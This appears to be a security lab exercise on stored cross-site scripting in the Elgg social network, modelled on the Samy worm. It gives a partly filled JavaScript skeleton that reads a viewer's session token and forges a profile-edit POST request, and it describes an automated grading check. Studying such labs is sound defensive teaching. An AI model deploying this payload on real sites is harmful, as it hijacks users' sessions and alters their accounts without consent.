Now the script in Samy's profile changes the "About Me" field of each user who views it. As in Task 4, it forges the request from the viewer's browser, and it does not spread itself yet; Task 6 makes it self-propagating.

1. Find out how a user edits their own profile in Elgg. With the Network tool open, edit and save your profile, and read the HTTP POST request that saving sends.
2. Write a script that sends the same request from the viewer's browser. This skeleton gets you started:

   ```html
   <script type="text/javascript">
   window.onload = function(){
     //JavaScript code to access user name, user guid, Time Stamp __elgg_ts
     //and Security Token __elgg_token
     var userName="&name="+elgg.session.user.name;
     var guid="&guid="+elgg.session.user.guid;
     var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
     var token="&__elgg_token="+elgg.security.token.__elgg_token;

     //Construct the content of your url.
     var content=...;     //FILL IN

     var samyGuid=...;    //FILL IN

     var sendurl=...;     //FILL IN

     if(elgg.session.user.guid!=samyGuid)           // ①
     {
        //Create and send Ajax request to modify profile
        var Ajax=null;
        Ajax=new XMLHttpRequest();
        Ajax.open("POST", sendurl, true);
        Ajax.setRequestHeader("Content-Type",
                              "application/x-www-form-urlencoded");
        Ajax.send(content);
     }
   }
   </script>
   ```

3. As in Task 4, put your script in the "About Me" field of Samy's profile, in Text mode.

> **Questions:**
>
> - **Question 3:** Why does the script need Line ①? Remove the line and repeat your attack: what happens, and why?

> **Check:** the Check empties Alice's profile (every field, her display name back to Alice, and no widgets or message board posts on her profile page), then logs in as Alice in a hidden tab of your Firefox and opens Samy's profile. It passes when her profile has changed afterwards, from that visit, and Samy's own profile has not changed. Do not use Elgg while it runs: if anyone else uses it meanwhile, the Check cannot tell what its visit did, and fails.
